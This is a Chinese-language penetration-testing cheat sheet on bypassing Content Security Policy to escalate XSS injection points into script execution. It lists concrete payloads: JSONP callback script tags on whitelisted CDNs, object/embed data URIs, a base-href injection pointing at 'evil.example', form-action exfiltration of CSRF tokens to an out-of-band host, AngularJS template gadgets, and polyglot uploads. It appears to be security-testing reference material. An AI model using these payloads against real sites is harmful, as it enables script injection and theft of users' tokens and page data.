# CSP 绕过与 XSS 链式利用卡片

> 绕过 CSP 是为了将受限的 HTML/XSS 注入点打穿为真实脚本执行；遇到 XSS 入口被 CSP 拦截时按以下优先级快速突围（基础 XSS 利用详见 [xss-test.md](xss-test.md)）。

## 1. 策略快速审计清单

- **`script-src` 含 `'unsafe-inline'` / `'unsafe-eval'` / `*` / `data:` / `http:`**：直接内联或加载外域脚本。
- **白名单 CDN / JSONP 端点**：`*.googleapis.com`、`*.cloudflare.com`、`*.alicdn.com`、`*.qq.com` 或同域 `/api/jsonp?callback=...` 可直接构造 `<script src="https://whitelisted/jsonp?callback=alert(document.domain)//">`。
- **缺 `object-src 'none'`**：尝试 `<object data="data:text/html,<script>...">` 或 `<embed>`。
- **缺 `base-uri 'self'`（配合 nonce/strict-dynamic）**：注入 `<base href="https://evil.example/">` 劫持后续相对路径脚本（如 `<script src="/app.js">`）。
- **缺 `form-action` / `connect-src` 宽松**：即使无法执行 JS，也可配合 [dangling-markup-test.md](dangling-markup-test.md) 或 `<form action="https://oast">` 外带页面 CSRF Token/内容。

## 2. 框架与微前端 Gadget 绕过

1. **AngularJS / Vue 模板注入**：白名单 CDN 引入 Angular/Vue 时，用 `<div ng-app>{{constructor.constructor('...')()}}</div>` 在 CSP `strict-dynamic` 或无 `unsafe-eval` 之外触发模板求值。
2. **File Upload / 同源静态托管**：将合法 `.js` 或多态文件（GIF/PDF polyglot）上传至允许域（见 [file-upload-test.md](file-upload-test.md)），再以 `<script src="/uploads/payload.js">` 引入。
3. **响应头覆盖**：结合 [crlf-injection-test.md](crlf-injection-test.md) 注入宽容的或干扰性策略头，或找未下发 CSP 头的同源静态/错误页通过 iframe/open 跨页操作 DOM。

## 3. 判定标准

- 必须结合真实 XSS 注入点在受目标 CSP 保护的页面内完成脚本执行或敏感数据外带。
